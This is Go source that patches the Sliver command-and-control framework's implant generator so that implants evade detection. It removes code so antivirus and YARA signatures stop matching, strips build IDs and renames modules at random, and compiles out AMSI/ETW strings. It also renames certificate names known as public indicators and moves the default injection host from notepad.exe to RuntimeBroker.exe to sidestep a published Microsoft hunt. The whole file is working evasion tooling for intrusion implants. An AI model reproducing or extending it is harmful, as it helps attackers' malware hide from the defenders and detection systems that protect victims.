package sliverfork

import (
	"bytes"
	_ "embed"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

//go:embed embed/polymorph.go.txt
var polymorphGo []byte

//go:embed embed/wasm_stub.go.txt
var wasmStubGo []byte

//go:embed embed/ssh_stub.go.txt
var sshStubGo []byte

//go:embed embed/screen_windows_stub.go.txt
var screenWindowsStubGo []byte

//go:embed embed/screen_linux_stub.go.txt
var screenLinuxStubGo []byte

//go:embed embed/dotnet_windows_stub.go.txt
var dotnetWindowsStubGo []byte

//go:embed embed/extension_windows_stub.go.txt
var extensionWindowsStubGo []byte

//go:embed embed/extension_darwin_stub.go.txt
var extensionDarwinStubGo []byte

//go:embed embed/tunnel_socks_stub.go.txt
var tunnelSocksStubGo []byte

//go:embed embed/tunnel_portfwd_stub.go.txt
var tunnelPortfwdStubGo []byte

//go:embed embed/tun_rportfwd_stub.go.txt
var tunRportfwdStubGo []byte

//go:embed embed/pivot_stub.go.txt
var pivotStubGo []byte

//go:embed embed/dump_windows_stub.go.txt
var dumpWindowsStubGo []byte

//go:embed embed/limits_windows_stub.go.txt
var limitsWindowsStubGo []byte

// generatorFileStubs are whole-file replacements for implant-side feature
// trimming. They keep the package API (so the generated implant still compiles)
// while removing a heavy dependency; the linker then drops the rest.
//
// This is *code removal*, not packing: the binary keeps its normal layout, so
// YARA/AV signatures that key on the removed symbols simply stop matching.
// Trim profiles for the implant compiler. The profile is fixed at teamserver
// build time because the implant sources are embedded in sliver-server.
const (
	// TrimLite (default): drop wasm/ssh/screenshot/execute-assembly/extensions/
	// tunnels/pivots. ~7.9 MB windows/amd64 exe instead of ~11.8 MB.
	TrimLite = "lite"
	// TrimMinimal: lite + no process dump (MiniDumpWriteDump) and no
	// IsDebuggerPresent startup probe.
	TrimMinimal = "minimal"
	// TrimMinimalPlus: minimal + the AMSI/ETW patch routines are compiled out and
	// the evasion package is unlinked (no amsi.dll / AmsiScanBuffer /
	// EtwEventWrite strings at all). Trade-off: execute-shellcode with a bypass
	// flag no longer patches anything.
	TrimMinimalPlus = "minimal+"
	// TrimFull: upstream implant sources (every feature).
	TrimFull = "full"
)

// NormalizeTrimLevel maps CLI/env spellings onto a profile name. Accepts the
// historic boolean form: "1"/"true"/"" -> lite, "0"/"false" -> full.
func NormalizeTrimLevel(s string) string {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "", "1", "true", "yes", "on", TrimLite:
		return TrimLite
	case "0", "false", "no", "off", TrimFull:
		return TrimFull
	case TrimMinimal:
		return TrimMinimal
	case TrimMinimalPlus, "minimalplus", "minimal-plus", "minimal_plus":
		return TrimMinimalPlus
	default:
		return TrimLite
	}
}

// trimRank orders the profiles so a stub/patch declared for one level also
// applies to the stricter ones (lite < minimal < minimal+ < full).
func trimRank(level string) int {
	switch level {
	case TrimFull:
		return 3
	case TrimMinimalPlus:
		return 2
	case TrimMinimal:
		return 1
	default:
		return 0
	}
}

type generatorFileStub struct {
	Rel  string
	ID   string
	Body []byte
	// Level is the minimum trim profile that applies this stub: "" (lite or
	// minimal) or "minimal". Full never applies stubs.
	Level string
}

var generatorFileStubs = []generatorFileStub{
	// Wasm extension runtime (wazero) — linked into every implant upstream.
	{Rel: "implant/sliver/extension/wasm.go", ID: "trim-wasm", Body: wasmStubGo},
	// SSH/Kerberos client (x/crypto/ssh + sshkrb5/gokrb5).
	{Rel: "implant/sliver/shell/ssh/ssh.go", ID: "trim-ssh", Body: sshStubGo},
	// Screenshot capture (kbinani + X11 binding stack).
	{Rel: "implant/sliver/screen/screenshot_windows.go", ID: "trim-screenshot-win", Body: screenWindowsStubGo},
	{Rel: "implant/sliver/screen/screenshot_linux.go", ID: "trim-screenshot-linux", Body: screenLinuxStubGo},
	// .NET execute-assembly (go-clr + CLR hosting).
	{Rel: "implant/sliver/taskrunner/dotnet_windows.go", ID: "trim-assembly", Body: dotnetWindowsStubGo},
	// In-memory COFF/ELF extension loaders (memmod / Binject universal).
	{Rel: "implant/sliver/extension/extension_windows.go", ID: "trim-extension-win", Body: extensionWindowsStubGo},
	{Rel: "implant/sliver/extension/extension_darwin.go", ID: "trim-extension-darwin", Body: extensionDarwinStubGo},
	// Tunnels: SOCKS5, TCP port forward, reverse port forward.
	{Rel: "implant/sliver/handlers/tunnel_handlers/socks_handler.go", ID: "trim-tunnels-socks", Body: tunnelSocksStubGo},
	{Rel: "implant/sliver/handlers/tunnel_handlers/portfwd_handler.go", ID: "trim-tunnels-portfwd", Body: tunnelPortfwdStubGo},
	{Rel: "implant/sliver/handlers/tun-rportfwd.go", ID: "trim-tunnels-rportfwd", Body: tunRportfwdStubGo},
	// Pivots (TCP / named pipe / peer).
	{Rel: "implant/sliver/handlers/pivot-handlers.go", ID: "trim-pivots", Body: pivotStubGo},
	// Minimal profile only: process dump (MiniDumpWriteDump) and the
	// IsDebuggerPresent startup probe. Both are pure static/behavioural tells on
	// Windows and neither is needed by a recon/exec-only operation.
	{Rel: "implant/sliver/procdump/dump_windows.go", ID: "minimal-no-procdump", Body: dumpWindowsStubGo, Level: "minimal"},
	{Rel: "implant/sliver/limits/limits_windows.go", ID: "minimal-no-antidebug", Body: limitsWindowsStubGo, Level: "minimal"},
}

// generatorPatch is a surgical edit to Sliver's implant compiler (the code
// sliver-server uses for exe / shellcode / shared). Applied to a checkout,
// then the operator rebuilds sliver-server. This UI is only a client.
type generatorPatch struct {
	Rel string
	Old string
	New string
	ID  string
}

var generatorPatches = []generatorPatch{
	{
		ID:  "donut-bypass-none",
		Rel: "server/generate/donut.go",
		Old: "\tdefaultDonutBypass   = wasmdonut.DonutBypassContinue",
		New: "\tdefaultDonutBypass   = 1 // none; Continue (3) is Win32/AMSI_Patch",
	},
	{
		ID:  "exports-startw-only",
		Rel: "client/command/generate/commands.go",
		Old: `"StartW,VoidFunc,DllInstall,DllRegisterServer,DllUnregisterServer"`,
		New: `"StartW"`,
	},
	{
		ID:  "inline-max-errors",
		Rel: "implant/sliver/runner/runner.go",
		Old: "transports.GetMaxConnectionErrors()",
		New: "{{.Config.MaxConnectionErrors}}",
	},
	{
		ID:  "rpc-polymorph-generate",
		Rel: "server/rpc/rpc-generate.go",
		Old: "\tif len(config.Exports) == 0 {\n\t\tconfig.Exports = []string{\"StartW\"}\n\t}",
		New: "\tgenerate.PolymorphConfig(config)",
	},
	{
		ID:  "rpc-polymorph-stage",
		Rel: "server/rpc/rpc-generate.go",
		Old: "\tif len(profile.Config.Exports) == 0 {\n\t\tprofile.Config.Exports = []string{\"StartW\"}\n\t}",
		New: "\tgenerate.PolymorphConfig(profile.Config)",
	},
	{
		ID:  "random-import-disguise",
		Rel: "server/generate/binaries.go",
		Old: "\t\tnewImportPrefix := path.Join(modResult.NewModule, \"runc\", \"cgroup\")",
		New: "\t\tnewImportPrefix := path.Join(modResult.NewModule, randomPathSeg(), randomPathSeg())",
	},
	// Upstream v1.7.3 bug: GenerateStage validates the *local* (still empty) `name`
	// instead of req.Name, so any explicitly named stage fails with
	// "name cannot be blank". Stage-0 delivery always names the stage.
	{
		ID:  "stage-name-check",
		Rel: "server/rpc/rpc-generate.go",
		Old: "\t} else if err := util.AllowedName(name); err != nil {",
		New: "\t} else if err := util.AllowedName(req.Name); err != nil { // sliverui: v1.7.3 checked the empty local var",
	},
	// The .pb.go descriptor blobs keep the stock module path as hex bytes;
	// RenameModule/RenameImport are AST based and leave "bishopfox/sliver" in the
	// implant. Rewrite the descriptor right after the module rename.
	{
		ID:  "polymorph-descriptor-hex",
		Rel: "server/generate/binaries.go",
		Old: "\t\tbuildLog.Infof(\"Renamed imports (%d files updated)\", importResult.FilesUpdated)\n",
		New: "\t\tbuildLog.Infof(\"Renamed imports (%d files updated)\", importResult.FilesUpdated)\n" +
			"\t\t// sliverui: drop the branded module path from the hex descriptor.\n" +
			"\t\trewriteDescriptorModule(sliverPkgDir, modResult.OldModule, modResult.NewModule)\n",
	},
	// Implant size: garble already adds "-s -w -buildid=" itself, but the plain
	// `go build` path passed an empty -ldflags, so non-obfuscated builds kept
	// DWARF + the symbol table (~25-40% of the file). Strip on both paths.
	// Same length is not required here (this is a Go source rewrite, not the
	// in-place protobuf rename), and one entry covers all 5 call sites.
	{
		ID:  "strip-without-garble",
		Rel: "server/generate/binaries.go",
		Old: "\tldflags := []string{\"\"} // Garble will automatically add \"-s -w -buildid=\"",
		New: "\tldflags := []string{\"-s -w -buildid=\"} // sliverui: strip DWARF/symtab + the Go build-ID cluster key",
	},
	// Upgrade path for trees patched before -buildid= was added: an implant's Go
	// build ID is a stable cluster key across rebuilds, so keep it empty.
	// NB: server/gogo appends each ldflags element as its own argv entry, so the
	// flags must stay a single space-separated string.
	{
		ID:  "strip-buildid-empty",
		Rel: "server/generate/binaries.go",
		Old: "\tldflags := []string{\"-s -w\"} // sliverui: strip DWARF/symtab even without garble",
		New: "\tldflags := []string{\"-s -w -buildid=\"} // sliverui: strip DWARF/symtab + the Go build-ID cluster key",
	},
	// Implant size: garble's "-literals" adds string-deobfuscation stubs (size +
	// build RAM). Keep "-tiny" (strip + smaller runtime), drop "-literals".
	{
		ID:  "garble-tiny-no-literals",
		Rel: "server/gogo/go.go",
		Old: "\tgarbleFlags := []string{\"-seed=random\", \"-literals\", \"-tiny\"}",
		New: "\tgarbleFlags := []string{\"-seed=random\", \"-tiny\"} // sliverui: -literals adds decoder stubs",
	},
	// Minimal+ (opt-in): stop calling the AMSI/ETW patch routines so the linker
	// drops them entirely (patchAmsi/patchEtw are their only call sites). That
	// removes the amsi.dll / AmsiScanBuffer / EtwEventWrite strings static
	// detectors key on, without touching the function bodies (unused functions
	// compile fine, unused variables would not).
	{
		ID:  "minimalplus-no-amsi",
		Rel: "implant/sliver/taskrunner/task_windows.go",
		Old: "\tif amsiBypass {\n\t\terr := patchAmsi()",
		New: "\tif amsiBypass {\n\t\terr := error(nil) // sliverui minimal+: AMSI patch call compiled out",
	},
	{
		ID:  "minimalplus-no-etw",
		Rel: "implant/sliver/taskrunner/task_windows.go",
		Old: "\t\terr := patchEtw()",
		New: "\t\terr := error(nil) // sliverui minimal+: ETW patch call compiled out",
	},
	{
		ID:  "minimalplus-no-evasion",
		Rel: "implant/sliver/taskrunner/task_windows.go",
		Old: "\t\terr := evasion.RefreshPE(ntdllPath)",
		New: "\t\terr := error(nil) // sliverui minimal+: evasion package unlinked",
	},
	{
		ID:  "minimalplus-no-evasion2",
		Rel: "implant/sliver/taskrunner/task_windows.go",
		Old: "\t\terr = evasion.RefreshPE(kernel32dllPath)",
		New: "\t\terr = nil // sliverui minimal+: evasion package unlinked",
	},
	{
		ID:  "minimalplus-drop-evasion-import",
		Rel: "implant/sliver/taskrunner/task_windows.go",
		Old: "\t\"github.com/bishopfox/sliver/implant/sliver/evasion\"\n",
		New: "",
	},
	// Trim: the runner is the last reference to the pivots package (handler stubs
	// already replaced pivot-handlers.go). Dropping these calls lets the linker
	// drop pivots + the named-pipe (go-winio) code from every implant.
	{
		ID:  "trim-pivots-runner-restart",
		Rel: "implant/sliver/runner/runner.go",
		Old: "\tpivots.RestartAllListeners(connection.Send)",
		New: "\t/* sliverui: pivots trimmed */",
	},
	{
		ID:  "trim-pivots-runner-stop",
		Rel: "implant/sliver/runner/runner.go",
		Old: "\tdefer pivots.StopAllListeners()",
		New: "\t/* sliverui: pivots trimmed */",
	},
	{
		ID:  "trim-pivots-runner-peerid",
		Rel: "implant/sliver/runner/runner.go",
		Old: "pivots.MyPeerID",
		New: "0",
	},
	{
		ID:  "trim-pivots-runner-import",
		Rel: "implant/sliver/runner/runner.go",
		Old: "\t\"github.com/bishopfox/sliver/implant/sliver/pivots\"\n",
		New: "",
	},
	// Public TLS IOCs (new installs only; existing ~/.sliver CAs are not rotated).
	// Stock v1.7.3 Old strings; same length so in-place rewrite stays aligned.
	{
		ID:  "ca-cn-workgroup",
		Rel: "server/certs/ca.go",
		Old: `GenerateCertificateAuthority(OperatorCA, "operators")`,
		New: `GenerateCertificateAuthority(OperatorCA, "workgroup")`,
	},
	{
		ID:  "mtls-cn-application",
		Rel: "server/transport/mtls.go",
		Old: `getOperatorServerTLSConfig("multiplayer")`,
		New: `getOperatorServerTLSConfig("application")`,
	},
	{
		ID:  "tailscale-cn-application",
		Rel: "server/transport/tailscale.go",
		Old: `getOperatorServerTLSConfig("multiplayer")`,
		New: `getOperatorServerTLSConfig("application")`,
	},
	// Microsoft 2022 hunt: default sacrificial notepad.exe host process.
	// CLI flag defaults only; CRT inject sequence is unchanged.
	{
		ID:  "exec-host-notepad",
		Rel: "client/command/exec/commands.go",
		Old: `"notepad.exe"`,
		New: `"RuntimeBroker.exe"`,
	},
	{
		ID:  "exec-host-notepad-path",
		Rel: "client/command/exec/commands.go",
		Old: "`c:\\windows\\system32\\notepad.exe`",
		New: "`c:\\windows\\system32\\RuntimeBroker.exe`",
	},
	{
		ID:  "alias-windows-host",
		Rel: "client/command/alias/load.go",
		Old: "windowsDefaultHostProc = `c:\\windows\\system32\\notepad.exe`",
		New: "windowsDefaultHostProc = `c:\\windows\\system32\\RuntimeBroker.exe`",
	},
}

// rewriteProtoPkgIdents applies the same protobuf package rename used on the
// tree (substring + generated hex literals) to an embedded stub body.
func rewriteProtoPkgIdents(body []byte, seed []byte) []byte {
	if len(seed) == 0 {
		return body
	}
	out, _ := rewriteNeedles(body, protoPkgNeedles, seed, false)
	for _, n := range protoPkgNeedles {
		neu := morphIdent([]byte(n), seed)
		if bytes.Equal([]byte(n), neu) {
			continue
		}
		out, _ = rewriteHexIdent(out, []byte(n), neu)
	}
	return out
}

func applyGeneratorPatches(root string, dry bool, level string, seed []byte, protoPkg bool, hits map[string]int) (changed []string, err error) {
	trim := level != TrimFull
	rank := trimRank(level)
	if !trim {
		// "full" profile: keep upstream implant sources so the generated implants
		// keep every feature (wazero/ssh/screenshot/tunnels/pivots/...).
		hits["trim-skipped"]++
	}
	for _, stub := range generatorFileStubs {
		if !trim {
			break
		}
		if trimRank(stub.Level) > rank {
			hits[stub.ID+"(needs-"+stub.Level+")"]++
			// Switching *down* a level on an already-patched checkout cannot
			// restore the upstream body; say so instead of silently leaving the
			// removal in place.
			if path := filepath.Join(root, filepath.FromSlash(stub.Rel)); path != "" {
				if cur, readErr := os.ReadFile(path); readErr == nil && bytes.Equal(cur, stub.Body) {
					hits[stub.ID+"(stale-"+stub.Level+")"]++
				}
			}
			continue
		}
		// Stubs are written after the proto-pkg walk, so their stock protobuf
		// import paths must be morphed here or the implant build fails with
		// "cannot find module providing package .../protobuf/commonpb".
		body := stub.Body
		if protoPkg {
			body = rewriteProtoPkgIdents(body, seed)
		}
		path := filepath.Join(root, filepath.FromSlash(stub.Rel))
		st, statErr := os.Stat(path)
		if statErr != nil {
			// Only rewrite files that exist upstream: never inject a new source
			// file into a package we do not know (different Sliver tag).
			hits[stub.ID+"(missing)"]++
			continue
		}
		if cur, readErr := os.ReadFile(path); readErr == nil && bytes.Equal(cur, body) {
			hits[stub.ID+"(already)"]++
			continue
		}
		hits[stub.ID]++
		changed = append(changed, stub.Rel)
		if dry {
			continue
		}
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			return changed, err
		}
		if err := os.WriteFile(path, body, st.Mode().Perm()); err != nil {
			return changed, fmt.Errorf("%s: %w", stub.Rel, err)
		}
	}

	polyRel := filepath.FromSlash("server/generate/polymorph.go")
	polyPath := filepath.Join(root, polyRel)
	if _, err := os.Stat(polyPath); err != nil {
		hits["polymorph.go"]++
		changed = append(changed, "server/generate/polymorph.go")
		if !dry {
			if err := os.MkdirAll(filepath.Dir(polyPath), 0o755); err != nil {
				return changed, err
			}
			if err := os.WriteFile(polyPath, polymorphGo, 0o644); err != nil {
				return changed, err
			}
		}
	} else {
		// polymorph.go is entirely ours: refresh it when the embedded copy changes
		// (trim stubs already self-heal this way), otherwise upgrades leave a stale
		// version in an existing checkout.
		cur, readErr := os.ReadFile(polyPath)
		if readErr == nil && !bytes.Equal(cur, polymorphGo) {
			hits["polymorph.go(updated)"]++
			changed = append(changed, "server/generate/polymorph.go")
			if !dry {
				if err := os.WriteFile(polyPath, polymorphGo, 0o644); err != nil {
					return changed, err
				}
			}
		} else {
			hits["polymorph.go(already)"]++
		}
	}
	for _, p := range generatorPatches {
		if !trim && strings.HasPrefix(p.ID, "trim-") {
			continue
		}
		if rank < trimRank(TrimMinimal) && strings.HasPrefix(p.ID, "minimal-") {
			continue
		}
		if rank < trimRank(TrimMinimalPlus) && strings.HasPrefix(p.ID, "minimalplus-") {
			continue
		}
		path := filepath.Join(root, filepath.FromSlash(p.Rel))
		raw, err := os.ReadFile(path)
		if err != nil {
			continue
		}
		old := []byte(p.Old)
		if !bytes.Contains(raw, old) {
			if bytes.Contains(raw, []byte(p.New)) {
				hits[p.ID+"(already)"]++
			}
			continue
		}
		n := bytes.Count(raw, old)
		next := bytes.ReplaceAll(raw, old, []byte(p.New))
		hits[p.ID] += n
		rel := p.Rel
		changed = append(changed, rel)
		if dry {
			continue
		}
		st, err := os.Stat(path)
		if err != nil {
			return changed, err
		}
		if err := os.WriteFile(path, next, st.Mode().Perm()); err != nil {
			return changed, fmt.Errorf("%s: %w", rel, err)
		}
	}
	return changed, nil
}
